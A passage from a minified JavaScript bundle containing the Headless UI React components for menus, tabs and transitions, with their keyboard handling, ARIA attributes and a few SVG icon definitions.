      itemsRef: p.createRef(),
      items: [],
      searchQuery: "",
      activeItemIndex: null,
      activationTrigger: 1,
    }),
    [{ menuState: a, itemsRef: o, buttonRef: i }, s] = l,
    u = q(t);
  ef(
    [i, o],
    (y, w) => {
      var x;
      s({ type: 1 }),
        ns(w, ts.Loose) ||
          (y.preventDefault(), (x = i.current) == null || x.focus());
    },
    a === 0
  );
  let d = _(() => {
      s({ type: 1 });
    }),
    v = p.useMemo(() => ({ open: a === 0, close: d }), [a, d]),
    g = { ref: u };
  return $.createElement(
    ps.Provider,
    { value: l },
    $.createElement(
      os,
      { value: H(a, { 0: re.Open, 1: re.Closed }) },
      G({ ourProps: g, theirProps: r, slot: v, defaultTag: X0, name: "Menu" })
    )
  );
}
let J0 = "button";
function q0(e, t) {
  var n;
  let r = Oe(),
    { id: l = `headlessui-menu-button-${r}`, ...a } = e,
    [o, i] = ka("Menu.Button"),
    s = q(o.buttonRef, t),
    u = Zr(),
    d = _((x) => {
      switch (x.key) {
        case D.Space:
        case D.Enter:
        case D.ArrowDown:
          x.preventDefault(),
            x.stopPropagation(),
            i({ type: 0 }),
            u.nextFrame(() => i({ type: 2, focus: tt.First }));
          break;
        case D.ArrowUp:
          x.preventDefault(),
            x.stopPropagation(),
            i({ type: 0 }),
            u.nextFrame(() => i({ type: 2, focus: tt.Last }));
          break;
      }
    }),
    v = _((x) => {
      switch (x.key) {
        case D.Space:
          x.preventDefault();
          break;
      }
    }),
    g = _((x) => {
      if (is(x.currentTarget)) return x.preventDefault();
      e.disabled ||
        (o.menuState === 0
          ? (i({ type: 1 }),
            u.nextFrame(() => {
              var k;
              return (k = o.buttonRef.current) == null
                ? void 0
                : k.focus({ preventScroll: !0 });
            }))
          : (x.preventDefault(), i({ type: 0 })));
    }),
    y = p.useMemo(() => ({ open: o.menuState === 0 }), [o]),
    w = {
      ref: s,
      id: l,
      type: rs(e, o.buttonRef),
      "aria-haspopup": "menu",
      "aria-controls": (n = o.itemsRef.current) == null ? void 0 : n.id,
      "aria-expanded": o.menuState === 0,
      onKeyDown: d,
      onKeyUp: v,
      onClick: g,
    };
  return G({
    ourProps: w,
    theirProps: a,
    slot: y,
    defaultTag: J0,
    name: "Menu.Button",
  });
}
let eh = "div",
  th = dt.RenderStrategy | dt.Static;
function nh(e, t) {
  var n, r;
  let l = Oe(),
    { id: a = `headlessui-menu-items-${l}`, ...o } = e,
    [i, s] = ka("Menu.Items"),
    u = q(i.itemsRef, t),
    d = Jn(i.itemsRef),
    v = Zr(),
    g = Jr(),
    y = g !== null ? (g & re.Open) === re.Open : i.menuState === 0;
  p.useEffect(() => {
    let c = i.itemsRef.current;
    c &&
      i.menuState === 0 &&
      c !== (d == null ? void 0 : d.activeElement) &&
      c.focus({ preventScroll: !0 });
  }, [i.menuState, i.itemsRef, d]),
    s1({
      container: i.itemsRef.current,
      enabled: i.menuState === 0,
      accept(c) {
        return c.getAttribute("role") === "menuitem"
          ? NodeFilter.FILTER_REJECT
          : c.hasAttribute("role")
          ? NodeFilter.FILTER_SKIP
          : NodeFilter.FILTER_ACCEPT;
      },
      walk(c) {
        c.setAttribute("role", "none");
      },
    });
  let w = _((c) => {
      var h, b;
      switch ((v.dispose(), c.key)) {
        case D.Space:
          if (i.searchQuery !== "")
            return (
              c.preventDefault(),
              c.stopPropagation(),
              s({ type: 3, value: c.key })
            );
        case D.Enter:
          if (
            (c.preventDefault(),
            c.stopPropagation(),
            s({ type: 1 }),
            i.activeItemIndex !== null)
          ) {
            let { dataRef: S } = i.items[i.activeItemIndex];
            (b = (h = S.current) == null ? void 0 : h.domRef.current) == null ||
              b.click();
          }
          Zd(i.buttonRef.current);
          break;
        case D.ArrowDown:
          return (
            c.preventDefault(),
            c.stopPropagation(),
            s({ type: 2, focus: tt.Next })
          );
        case D.ArrowUp:
          return (
            c.preventDefault(),
            c.stopPropagation(),
            s({ type: 2, focus: tt.Previous })
          );
        case D.Home:
        case D.PageUp:
          return (
            c.preventDefault(),
            c.stopPropagation(),
            s({ type: 2, focus: tt.First })
          );
        case D.End:
        case D.PageDown:
          return (
            c.preventDefault(),
            c.stopPropagation(),
            s({ type: 2, focus: tt.Last })
          );
        case D.Escape:
          c.preventDefault(),
            c.stopPropagation(),
            s({ type: 1 }),
            at().nextFrame(() => {
              var S;
              return (S = i.buttonRef.current) == null
                ? void 0
                : S.focus({ preventScroll: !0 });
            });
          break;
        case D.Tab:
          c.preventDefault(),
            c.stopPropagation(),
            s({ type: 1 }),
            at().nextFrame(() => {
              l1(i.buttonRef.current, c.shiftKey ? oe.Previous : oe.Next);
            });
          break;
        default:
          c.key.length === 1 &&
            (s({ type: 3, value: c.key }),
            v.setTimeout(() => s({ type: 4 }), 350));
          break;
      }
    }),
    x = _((c) => {
      switch (c.key) {
        case D.Space:
          c.preventDefault();
          break;
      }
    }),
    k = p.useMemo(() => ({ open: i.menuState === 0 }), [i]),
    m = {
      "aria-activedescendant":
        i.activeItemIndex === null || (n = i.items[i.activeItemIndex]) == null
          ? void 0
          : n.id,
      "aria-labelledby": (r = i.buttonRef.current) == null ? void 0 : r.id,
      id: a,
      onKeyDown: w,
      onKeyUp: x,
      role: "menu",
      tabIndex: 0,
      ref: u,
    };
  return G({
    ourProps: m,
    theirProps: o,
    slot: k,
    defaultTag: eh,
    features: th,
    visible: y,
    name: "Menu.Items",
  });
}
let rh = p.Fragment;
function lh(e, t) {
  let n = Oe(),
    { id: r = `headlessui-menu-item-${n}`, disabled: l = !1, ...a } = e,
    [o, i] = ka("Menu.Item"),
    s = o.activeItemIndex !== null ? o.items[o.activeItemIndex].id === r : !1,
    u = p.useRef(null),
    d = q(t, u);
  te(() => {
    if (o.__demoMode || o.menuState !== 0 || !s || o.activationTrigger === 0)
      return;
    let S = at();
    return (
      S.requestAnimationFrame(() => {
        var N, P;
        (P = (N = u.current) == null ? void 0 : N.scrollIntoView) == null ||
          P.call(N, { block: "nearest" });
      }),
      S.dispose
    );
  }, [o.__demoMode, u, s, o.menuState, o.activationTrigger, o.activeItemIndex]);
  let v = H0(u),
    g = p.useRef({
      disabled: l,
      domRef: u,
      get textValue() {
        return v();
      },
    });
  te(() => {
    g.current.disabled = l;
  }, [g, l]),
    te(
      () => (i({ type: 5, id: r, dataRef: g }), () => i({ type: 6, id: r })),
      [g, r]
    );
  let y = _(() => {
      i({ type: 1 });
    }),
    w = _((S) => {
      if (l) return S.preventDefault();
      i({ type: 1 }), Zd(o.buttonRef.current);
    }),
    x = _(() => {
      if (l) return i({ type: 2, focus: tt.Nothing });
      i({ type: 2, focus: tt.Specific, id: r });
    }),
    k = i1(),
    m = _((S) => k.update(S)),
    c = _((S) => {
      k.wasMoved(S) &&
        (l || s || i({ type: 2, focus: tt.Specific, id: r, trigger: 0 }));
    }),
    h = _((S) => {
      k.wasMoved(S) && (l || (s && i({ type: 2, focus: tt.Nothing })));
    }),
    b = p.useMemo(() => ({ active: s, disabled: l, close: y }), [s, l, y]);
  return G({
    ourProps: {
      id: r,
      ref: d,
      role: "menuitem",
      tabIndex: l === !0 ? void 0 : -1,
      "aria-disabled": l === !0 ? !0 : void 0,
      disabled: void 0,
      onClick: w,
      onFocus: x,
      onPointerEnter: m,
      onMouseEnter: m,
      onPointerMove: c,
      onMouseMove: c,
      onPointerLeave: h,
      onMouseLeave: h,
    },
    theirProps: a,
    slot: b,
    defaultTag: rh,
    name: "Menu.Item",
  });
}
let ah = K(Z0),
  oh = K(q0),
  ih = K(nh),
  sh = K(lh),
  cr = Object.assign(ah, { Button: oh, Items: ih, Item: sh });
function uh(e = 0) {
  let [t, n] = p.useState(e),
    r = qn(),
    l = p.useCallback(
      (s) => {
        r.current && n((u) => u | s);
      },
      [t, r]
    ),
    a = p.useCallback((s) => !!(t & s), [t]),
    o = p.useCallback(
      (s) => {
        r.current && n((u) => u & ~s);
      },
      [n, r]
    ),
    i = p.useCallback(
      (s) => {
        r.current && n((u) => u ^ s);
      },
      [n]
    );
  return { flags: t, addFlag: l, hasFlag: a, removeFlag: o, toggleFlag: i };
}
function ch({ onFocus: e }) {
  let [t, n] = p.useState(!0),
    r = qn();
  return t
    ? $.createElement(Hr, {
        as: "button",
        type: "button",
        features: Br.Focusable,
        onFocus: (l) => {
          l.preventDefault();
          let a,
            o = 50;
          function i() {
            if (o-- <= 0) {
              a && cancelAnimationFrame(a);
              return;
            }
            if (e()) {
              if ((cancelAnimationFrame(a), !r.current)) return;
              n(!1);
              return;
            }
            a = requestAnimationFrame(i);
          }
          a = requestAnimationFrame(i);
        },
      })
    : null;
}
const vf = p.createContext(null);
function dh() {
  return {
    groups: new Map(),
    get(e, t) {
      var n;
      let r = this.groups.get(e);
      r || ((r = new Map()), this.groups.set(e, r));
      let l = (n = r.get(t)) != null ? n : 0;
      r.set(t, l + 1);
      let a = Array.from(r.keys()).indexOf(t);
      function o() {
        let i = r.get(t);
        i > 1 ? r.set(t, i - 1) : r.delete(t);
      }
      return [a, o];
    },
  };
}
function fh({ children: e }) {
  let t = p.useRef(dh());
  return p.createElement(vf.Provider, { value: t }, e);
}
function gf(e) {
  let t = p.useContext(vf);
  if (!t)
    throw new Error("You must wrap your component in a <StableCollection>");
  let n = ph(),
    [r, l] = t.current.get(e, n);
  return p.useEffect(() => l, []), r;
}
function ph() {
  var e, t, n;
  let r =
    (n =
      (t =
        (e = p.__SECRET_INTERNALS_DO_NOT_USE_OR_YOU_WILL_BE_FIRED) == null
          ? void 0
          : e.ReactCurrentOwner) == null
        ? void 0
        : t.current) != null
      ? n
      : null;
  if (!r) return Symbol();
  let l = [],
    a = r;
  for (; a; ) l.push(a.index), (a = a.return);
  return "$." + l.join(".");
}
var mh = ((e) => (
    (e[(e.Forwards = 0)] = "Forwards"), (e[(e.Backwards = 1)] = "Backwards"), e
  ))(mh || {}),
  hh = ((e) => (
    (e[(e.Less = -1)] = "Less"),
    (e[(e.Equal = 0)] = "Equal"),
    (e[(e.Greater = 1)] = "Greater"),
    e
  ))(hh || {}),
  vh = ((e) => (
    (e[(e.SetSelectedIndex = 0)] = "SetSelectedIndex"),
    (e[(e.RegisterTab = 1)] = "RegisterTab"),
    (e[(e.UnregisterTab = 2)] = "UnregisterTab"),
    (e[(e.RegisterPanel = 3)] = "RegisterPanel"),
    (e[(e.UnregisterPanel = 4)] = "UnregisterPanel"),
    e
  ))(vh || {});
let gh = {
    0(e, t) {
      var n;
      let r = ln(e.tabs, (d) => d.current),
        l = ln(e.panels, (d) => d.current),
        a = r.filter((d) => {
          var v;
          return !((v = d.current) != null && v.hasAttribute("disabled"));
        }),
        o = { ...e, tabs: r, panels: l };
      if (t.index < 0 || t.index > r.length - 1) {
        let d = H(Math.sign(t.index - e.selectedIndex), {
          [-1]: () => 1,
          0: () =>
            H(Math.sign(t.index), { [-1]: () => 0, 0: () => 0, 1: () => 1 }),
          1: () => 0,
        });
        if (a.length === 0) return o;
        let v = H(d, {
          0: () => r.indexOf(a[0]),
          1: () => r.indexOf(a[a.length - 1]),
        });
        return { ...o, selectedIndex: v === -1 ? e.selectedIndex : v };
      }
      let i = r.slice(0, t.index),
        s = [...r.slice(t.index), ...i].find((d) => a.includes(d));
      if (!s) return o;
      let u = (n = r.indexOf(s)) != null ? n : e.selectedIndex;
      return u === -1 && (u = e.selectedIndex), { ...o, selectedIndex: u };
    },
    1(e, t) {
      var n;
      if (e.tabs.includes(t.tab)) return e;
      let r = e.tabs[e.selectedIndex],
        l = ln([...e.tabs, t.tab], (o) => o.current),
        a = (n = l.indexOf(r)) != null ? n : e.selectedIndex;
      return (
        a === -1 && (a = e.selectedIndex), { ...e, tabs: l, selectedIndex: a }
      );
    },
    2(e, t) {
      return { ...e, tabs: e.tabs.filter((n) => n !== t.tab) };
    },
    3(e, t) {
      return e.panels.includes(t.panel)
        ? e
        : { ...e, panels: ln([...e.panels, t.panel], (n) => n.current) };
    },
    4(e, t) {
      return { ...e, panels: e.panels.filter((n) => n !== t.panel) };
    },
  },
  ms = p.createContext(null);
ms.displayName = "TabsDataContext";
function Qn(e) {
  let t = p.useContext(ms);
  if (t === null) {
    let n = new Error(`<${e} /> is missing a parent <Tab.Group /> component.`);
    throw (Error.captureStackTrace && Error.captureStackTrace(n, Qn), n);
  }
  return t;
}
let hs = p.createContext(null);
hs.displayName = "TabsActionsContext";
function vs(e) {
  let t = p.useContext(hs);
  if (t === null) {
    let n = new Error(`<${e} /> is missing a parent <Tab.Group /> component.`);
    throw (Error.captureStackTrace && Error.captureStackTrace(n, vs), n);
  }
  return t;
}
function yh(e, t) {
  return H(t.type, gh, e, t);
}
let wh = p.Fragment;
function xh(e, t) {
  let {
    defaultIndex: n = 0,
    vertical: r = !1,
    manual: l = !1,
    onChange: a,
    selectedIndex: o = null,
    ...i
  } = e;
  const s = r ? "vertical" : "horizontal",
    u = l ? "manual" : "auto";
  let d = o !== null,
    v = q(t),
    [g, y] = p.useReducer(yh, { selectedIndex: o ?? n, tabs: [], panels: [] }),
    w = p.useMemo(
      () => ({ selectedIndex: g.selectedIndex }),
      [g.selectedIndex]
    ),
    x = He(a || (() => {})),
    k = He(g.tabs),
    m = p.useMemo(() => ({ orientation: s, activation: u, ...g }), [s, u, g]),
    c = _((C) => (y({ type: 1, tab: C }), () => y({ type: 2, tab: C }))),
    h = _((C) => (y({ type: 3, panel: C }), () => y({ type: 4, panel: C }))),
    b = _((C) => {
      S.current !== C && x.current(C), d || y({ type: 0, index: C });
    }),
    S = He(d ? e.selectedIndex : g.selectedIndex),
    N = p.useMemo(() => ({ registerTab: c, registerPanel: h, change: b }), []);
  te(() => {
    y({ type: 0, index: o ?? n });
  }, [o]),
    te(() => {
      if (S.current === void 0 || g.tabs.length <= 0) return;
      let C = ln(g.tabs, (I) => I.current);
      C.some((I, T) => g.tabs[T] !== I) && b(C.indexOf(g.tabs[S.current]));
    });
  let P = { ref: v };
  return $.createElement(
    fh,
    null,
    $.createElement(
      hs.Provider,
      { value: N },
      $.createElement(
        ms.Provider,
        { value: m },
        m.tabs.length <= 0 &&
          $.createElement(ch, {
            onFocus: () => {
              var C, I;
              for (let T of k.current)
                if (((C = T.current) == null ? void 0 : C.tabIndex) === 0)
                  return (I = T.current) == null || I.focus(), !0;
              return !1;
            },
          }),
        G({ ourProps: P, theirProps: i, slot: w, defaultTag: wh, name: "Tabs" })
      )
    )
  );
}
let bh = "div";
function kh(e, t) {
  let { orientation: n, selectedIndex: r } = Qn("Tab.List"),
    l = q(t);
  return G({
    ourProps: { ref: l, role: "tablist", "aria-orientation": n },
    theirProps: e,
    slot: { selectedIndex: r },
    defaultTag: bh,
    name: "Tabs.List",
  });
}
let Sh = "button";
function Eh(e, t) {
  var n, r;
  let l = Oe(),
    { id: a = `headlessui-tabs-tab-${l}`, ...o } = e,
    {
      orientation: i,
      activation: s,
      selectedIndex: u,
      tabs: d,
      panels: v,
    } = Qn("Tab"),
    g = vs("Tab"),
    y = Qn("Tab"),
    w = p.useRef(null),
    x = q(w, t);
  te(() => g.registerTab(w), [g, w]);
  let k = gf("tabs"),
    m = d.indexOf(w);
  m === -1 && (m = k);
  let c = m === u,
    h = _((T) => {
      var A;
      let fe = T();
      if (fe === $n.Success && s === "auto") {
        let je = (A = Zn(w)) == null ? void 0 : A.activeElement,
          Ke = y.tabs.findIndex((Ye) => Ye.current === je);
        Ke !== -1 && g.change(Ke);
      }
      return fe;
    }),
    b = _((T) => {
      let A = d.map((fe) => fe.current).filter(Boolean);
      if (T.key === D.Space || T.key === D.Enter) {
        T.preventDefault(), T.stopPropagation(), g.change(m);
        return;
      }
      switch (T.key) {
        case D.Home:
        case D.PageUp:
          return (
            T.preventDefault(), T.stopPropagation(), h(() => et(A, oe.First))
          );
        case D.End:
        case D.PageDown:
          return (
            T.preventDefault(), T.stopPropagation(), h(() => et(A, oe.Last))
          );
      }
      if (
        h(() =>
          H(i, {
            vertical() {
              return T.key === D.ArrowUp
                ? et(A, oe.Previous | oe.WrapAround)
                : T.key === D.ArrowDown
                ? et(A, oe.Next | oe.WrapAround)
                : $n.Error;
            },
            horizontal() {
              return T.key === D.ArrowLeft
                ? et(A, oe.Previous | oe.WrapAround)
                : T.key === D.ArrowRight
                ? et(A, oe.Next | oe.WrapAround)
                : $n.Error;
            },
          })
        ) === $n.Success
      )
        return T.preventDefault();
    }),
    S = p.useRef(!1),
    N = _(() => {
      var T;
      S.current ||
        ((S.current = !0),
        (T = w.current) == null || T.focus({ preventScroll: !0 }),
        g.change(m),
        Xr(() => {
          S.current = !1;
        }));
    }),
    P = _((T) => {
      T.preventDefault();
    }),
    C = p.useMemo(() => ({ selected: c }), [c]),
    I = {
      ref: x,
      onKeyDown: b,
      onMouseDown: P,
      onClick: N,
      id: a,
      role: "tab",
      type: rs(e, w),
      "aria-controls":
        (r = (n = v[m]) == null ? void 0 : n.current) == null ? void 0 : r.id,
      "aria-selected": c,
      tabIndex: c ? 0 : -1,
    };
  return G({
    ourProps: I,
    theirProps: o,
    slot: C,
    defaultTag: Sh,
    name: "Tabs.Tab",
  });
}
let Nh = "div";
function Ch(e, t) {
  let { selectedIndex: n } = Qn("Tab.Panels"),
    r = q(t),
    l = p.useMemo(() => ({ selectedIndex: n }), [n]);
  return G({
    ourProps: { ref: r },
    theirProps: e,
    slot: l,
    defaultTag: Nh,
    name: "Tabs.Panels",
  });
}
let Ph = "div",
  Th = dt.RenderStrategy | dt.Static;
function Lh(e, t) {
  var n, r, l, a;
  let o = Oe(),
    { id: i = `headlessui-tabs-panel-${o}`, tabIndex: s = 0, ...u } = e,
    { selectedIndex: d, tabs: v, panels: g } = Qn("Tab.Panel"),
    y = vs("Tab.Panel"),
    w = p.useRef(null),
    x = q(w, t);
  te(() => y.registerPanel(w), [y, w]);
  let k = gf("panels"),
    m = g.indexOf(w);
  m === -1 && (m = k);
  let c = m === d,
    h = p.useMemo(() => ({ selected: c }), [c]),
    b = {
      ref: x,
      id: i,
      role: "tabpanel",
      "aria-labelledby":
        (r = (n = v[m]) == null ? void 0 : n.current) == null ? void 0 : r.id,
      tabIndex: c ? s : -1,
    };
  return !c && ((l = u.unmount) == null || l) && !((a = u.static) != null && a)
    ? $.createElement(Hr, { as: "span", "aria-hidden": "true", ...b })
    : G({
        ourProps: b,
        theirProps: u,
        slot: h,
        defaultTag: Ph,
        features: Th,
        visible: c,
        name: "Tabs.Panel",
      });
}
let jh = K(Eh),
  $h = K(xh),
  _h = K(kh),
  Fh = K(Ch),
  Rh = K(Lh),
  Zt = Object.assign(jh, { Group: $h, List: _h, Panels: Fh, Panel: Rh });
function Ih(e) {
  let t = { called: !1 };
  return (...n) => {
    if (!t.called) return (t.called = !0), e(...n);
  };
}
function lo(e, ...t) {
  e && t.length > 0 && e.classList.add(...t);
}
function ao(e, ...t) {
  e && t.length > 0 && e.classList.remove(...t);
}
function Mh(e, t) {
  let n = at();
  if (!e) return n.dispose;
  let { transitionDuration: r, transitionDelay: l } = getComputedStyle(e),
    [a, o] = [r, l].map((s) => {
      let [u = 0] = s
        .split(",")
        .filter(Boolean)
        .map((d) => (d.includes("ms") ? parseFloat(d) : parseFloat(d) * 1e3))
        .sort((d, v) => v - d);
      return u;
    }),
    i = a + o;
  if (i !== 0) {
    n.group((u) => {
      u.setTimeout(() => {
        t(), u.dispose();
      }, i),
        u.addEventListener(e, "transitionrun", (d) => {
          d.target === d.currentTarget && u.dispose();
        });
    });
    let s = n.addEventListener(e, "transitionend", (u) => {
      u.target === u.currentTarget && (t(), s());
    });
  } else t();
  return n.add(() => t()), n.dispose;
}
function Dh(e, t, n, r) {
  let l = n ? "enter" : "leave",
    a = at(),
    o = r !== void 0 ? Ih(r) : () => {};
  l === "enter" && (e.removeAttribute("hidden"), (e.style.display = ""));
  let i = H(l, { enter: () => t.enter, leave: () => t.leave }),
    s = H(l, { enter: () => t.enterTo, leave: () => t.leaveTo }),
    u = H(l, { enter: () => t.enterFrom, leave: () => t.leaveFrom });
  return (
    ao(
      e,
      ...t.base,
      ...t.enter,
      ...t.enterTo,
      ...t.enterFrom,
      ...t.leave,
      ...t.leaveFrom,
      ...t.leaveTo,
      ...t.entered
    ),
    lo(e, ...t.base, ...i, ...u),
    a.nextFrame(() => {
      ao(e, ...t.base, ...i, ...u),
        lo(e, ...t.base, ...i, ...s),
        Mh(
          e,
          () => (ao(e, ...t.base, ...i), lo(e, ...t.base, ...t.entered), o())
        );
    }),
    a.dispose
  );
}
function Oh({
  immediate: e,
  container: t,
  direction: n,
  classes: r,
  onStart: l,
  onStop: a,
}) {
  let o = qn(),
    i = Zr(),
    s = He(n);
  te(() => {
    e && (s.current = "enter");
  }, [e]),
    te(() => {
      let u = at();
      i.add(u.dispose);
      let d = t.current;
      if (d && s.current !== "idle" && o.current)
        return (
          u.dispose(),
          l.current(s.current),
          u.add(
            Dh(d, r.current, s.current === "enter", () => {
              u.dispose(), a.current(s.current);
            })
          ),
          u.dispose
        );
    }, [n]);
}
function Ct(e = "") {
  return e.split(/\s+/).filter((t) => t.length > 1);
}
let Sa = p.createContext(null);
Sa.displayName = "TransitionContext";
var zh = ((e) => ((e.Visible = "visible"), (e.Hidden = "hidden"), e))(zh || {});
function Ah() {
  let e = p.useContext(Sa);
  if (e === null)
    throw new Error(
      "A <Transition.Child /> is used but it is missing a parent <Transition /> or <Transition.Root />."
    );
  return e;
}
function Wh() {
  let e = p.useContext(Ea);
  if (e === null)
    throw new Error(
      "A <Transition.Child /> is used but it is missing a parent <Transition /> or <Transition.Root />."
    );
  return e;
}
let Ea = p.createContext(null);
Ea.displayName = "NestingContext";
function Na(e) {
  return "children" in e
    ? Na(e.children)
    : e.current
        .filter(({ el: t }) => t.current !== null)
        .filter(({ state: t }) => t === "visible").length > 0;
}
function yf(e, t) {
  let n = He(e),
    r = p.useRef([]),
    l = qn(),
    a = Zr(),
    o = _((y, w = Rt.Hidden) => {
      let x = r.current.findIndex(({ el: k }) => k === y);
      x !== -1 &&
        (H(w, {
          [Rt.Unmount]() {
            r.current.splice(x, 1);
          },
          [Rt.Hidden]() {
            r.current[x].state = "hidden";
          },
        }),
        a.microTask(() => {
          var k;
          !Na(r) && l.current && ((k = n.current) == null || k.call(n));
        }));
    }),
    i = _((y) => {
      let w = r.current.find(({ el: x }) => x === y);
      return (
        w
          ? w.state !== "visible" && (w.state = "visible")
          : r.current.push({ el: y, state: "visible" }),
        () => o(y, Rt.Unmount)
      );
    }),
    s = p.useRef([]),
    u = p.useRef(Promise.resolve()),
    d = p.useRef({ enter: [], leave: [], idle: [] }),
    v = _((y, w, x) => {
      s.current.splice(0),
        t &&
          (t.chains.current[w] = t.chains.current[w].filter(([k]) => k !== y)),
        t == null ||
          t.chains.current[w].push([
            y,
            new Promise((k) => {
              s.current.push(k);
            }),
          ]),
        t == null ||
          t.chains.current[w].push([
            y,
            new Promise((k) => {
              Promise.all(d.current[w].map(([m, c]) => c)).then(() => k());
            }),
          ]),
        w === "enter"
          ? (u.current = u.current
              .then(() => (t == null ? void 0 : t.wait.current))
              .then(() => x(w)))
          : x(w);
    }),
    g = _((y, w, x) => {
      Promise.all(d.current[w].splice(0).map(([k, m]) => m))
        .then(() => {
          var k;
          (k = s.current.shift()) == null || k();
        })
        .then(() => x(w));
    });
  return p.useMemo(
    () => ({
      children: r,
      register: i,
      unregister: o,
      onStart: v,
      onStop: g,
      wait: u,
      chains: d,
    }),
    [i, o, r, v, g, d, u]
  );
}
function Uh() {}
let Bh = ["beforeEnter", "afterEnter", "beforeLeave", "afterLeave"];
function Iu(e) {
  var t;
  let n = {};
  for (let r of Bh) n[r] = (t = e[r]) != null ? t : Uh;
  return n;
}
function Hh(e) {
  let t = p.useRef(Iu(e));
  return (
    p.useEffect(() => {
      t.current = Iu(e);
    }, [e]),
    t
  );
}
let Vh = "div",
  wf = dt.RenderStrategy;
function Qh(e, t) {
  var n, r;
  let {
      beforeEnter: l,
      afterEnter: a,
      beforeLeave: o,
      afterLeave: i,
      enter: s,
      enterFrom: u,
      enterTo: d,
      entered: v,
      leave: g,
      leaveFrom: y,
      leaveTo: w,
      ...x
    } = e,
    k = p.useRef(null),
    m = q(k, t),
    c = (n = x.unmount) == null || n ? Rt.Unmount : Rt.Hidden,
    { show: h, appear: b, initial: S } = Ah(),
    [N, P] = p.useState(h ? "visible" : "hidden"),
    C = Wh(),
    { register: I, unregister: T } = C;
  p.useEffect(() => I(k), [I, k]),
    p.useEffect(() => {
      if (c === Rt.Hidden && k.current) {
        if (h && N !== "visible") {
          P("visible");
          return;
        }
        return H(N, { hidden: () => T(k), visible: () => I(k) });
      }
    }, [N, k, I, T, h, c]);
  let A = He({
      base: Ct(x.className),
      enter: Ct(s),
      enterFrom: Ct(u),
      enterTo: Ct(d),
      entered: Ct(v),
      leave: Ct(g),
      leaveFrom: Ct(y),
      leaveTo: Ct(w),
    }),
    fe = Hh({ beforeEnter: l, afterEnter: a, beforeLeave: o, afterLeave: i }),
    je = Xn();
  p.useEffect(() => {
    if (je && N === "visible" && k.current === null)
      throw new Error(
        "Did you forget to passthrough the `ref` to the actual DOM node?"
      );
  }, [k, N, je]);
  let Ke = S && !b,
    Ye = b && h && S,
    Gt = !je || Ke ? "idle" : h ? "enter" : "leave",
    Ge = uh(0),
    L = _((ue) =>
      H(ue, {
        enter: () => {
          Ge.addFlag(re.Opening), fe.current.beforeEnter();
        },
        leave: () => {
          Ge.addFlag(re.Closing), fe.current.beforeLeave();
        },
        idle: () => {},
      })
    ),
    F = _((ue) =>
      H(ue, {
        enter: () => {
          Ge.removeFlag(re.Opening), fe.current.afterEnter();
        },
        leave: () => {
          Ge.removeFlag(re.Closing), fe.current.afterLeave();
        },
        idle: () => {},
      })
    ),
    R = yf(() => {
      P("hidden"), T(k);
    }, C),
    W = p.useRef(!1);
  Oh({
    immediate: Ye,
    container: k,
    classes: A,
    direction: Gt,
    onStart: He((ue) => {
      (W.current = !0), R.onStart(k, ue, L);
    }),
    onStop: He((ue) => {
      (W.current = !1),
        R.onStop(k, ue, F),
        ue === "leave" && !Na(R) && (P("hidden"), T(k));
    }),
  });
  let U = x,
    Xt = { ref: m };
  return (
    Ye
      ? (U = {
          ...U,
          className: ra(
            x.className,
            ...A.current.enter,
            ...A.current.enterFrom
          ),
        })
      : W.current &&
        ((U.className = ra(
          x.className,
          (r = k.current) == null ? void 0 : r.className
        )),
        U.className === "" && delete U.className),
    $.createElement(
      Ea.Provider,
      { value: R },
      $.createElement(
        os,
        { value: H(N, { visible: re.Open, hidden: re.Closed }) | Ge.flags },
        G({
          ourProps: Xt,
          theirProps: U,
          defaultTag: Vh,
          features: wf,
          visible: N === "visible",
          name: "Transition.Child",
        })
      )
    )
  );
}
function Kh(e, t) {
  let { show: n, appear: r = !1, unmount: l = !0, ...a } = e,
    o = p.useRef(null),
    i = q(o, t);
  Xn();
  let s = Jr();
  if (
    (n === void 0 && s !== null && (n = (s & re.Open) === re.Open),
    ![!0, !1].includes(n))
  )
    throw new Error(
      "A <Transition /> is used but it is missing a `show={true | false}` prop."
    );
  let [u, d] = p.useState(n ? "visible" : "hidden"),
    v = yf(() => {
      d("hidden");
    }),
    [g, y] = p.useState(!0),
    w = p.useRef([n]);
  te(() => {
    g !== !1 &&
      w.current[w.current.length - 1] !== n &&
      (w.current.push(n), y(!1));
  }, [w, n]);
  let x = p.useMemo(() => ({ show: n, appear: r, initial: g }), [n, r, g]);
  p.useEffect(() => {
    if (n) d("visible");
    else if (!Na(v)) d("hidden");
    else {
      let h = o.current;
      if (!h) return;
      let b = h.getBoundingClientRect();
      b.x === 0 && b.y === 0 && b.width === 0 && b.height === 0 && d("hidden");
    }
  }, [n, v]);
  let k = { unmount: l },
    m = _(() => {
      var h;
      g && y(!1), (h = e.beforeEnter) == null || h.call(e);
    }),
    c = _(() => {
      var h;
      g && y(!1), (h = e.beforeLeave) == null || h.call(e);
    });
  return $.createElement(
    Ea.Provider,
    { value: v },
    $.createElement(
      Sa.Provider,
      { value: x },
      G({
        ourProps: {
          ...k,
          as: p.Fragment,
          children: $.createElement(xf, {
            ref: i,
            ...k,
            ...a,
            beforeEnter: m,
            beforeLeave: c,
          }),
        },
        theirProps: {},
        defaultTag: p.Fragment,
        features: wf,
        visible: u === "visible",
        name: "Transition",
      })
    )
  );
}
function Yh(e, t) {
  let n = p.useContext(Sa) !== null,
    r = Jr() !== null;
  return $.createElement(
    $.Fragment,
    null,
    !n && r
      ? $.createElement(ai, { ref: t, ...e })
      : $.createElement(xf, { ref: t, ...e })
  );
}
let ai = K(Kh),
  xf = K(Qh),
  Gh = K(Yh),
  we = Object.assign(ai, { Child: Gh, Root: ai });
const oi = {
    menu: f.jsx("svg", {
      xmlns: "http://www.w3.org/2000/svg",
      viewBox: "0 0 24 24",
      children: f.jsx("path", {
        d: "M3,6H21V8H3V6M3,11H21V13H3V11M3,16H21V18H3V16Z",
      }),
    }),
    close: f.jsx("svg", {
      xmlns: "http://www.w3.org/2000/svg",
      viewBox: "0 0 24 24",
      children: f.jsx("path", {
        d: "M19,6.41L17.59,5L12,10.59L6.41,5L5,6.41L10.59,12L5,17.59L6.41,19L12,13.41L17.59,19L19,17.59L13.41,12L19,6.41Z",
      }),
    }),
    shuriken: f.jsx("svg", {
      xmlns: "http://www.w3.org/2000/svg",
      viewBox: "0 0 24 24",
      children: f.jsx("path", {
        d: "M14.5 9.5L12 2L9.5 9.5L2 12L9.5 14.5L12 22L14.5 14.5L22 12L14.5 9.5M12 13.7C11.1 13.7 10.3 13 10.3 12C10.3 11.1 11 10.3 12 10.3C12.9 10.3 13.7 11 13.7 12C13.7 12.9 12.9 13.7 12 13.7Z",
      }),
    }),
  },
  en = (...e) => e.filter(Boolean).join(" "),
  un = ({
    variant: e = "filled",
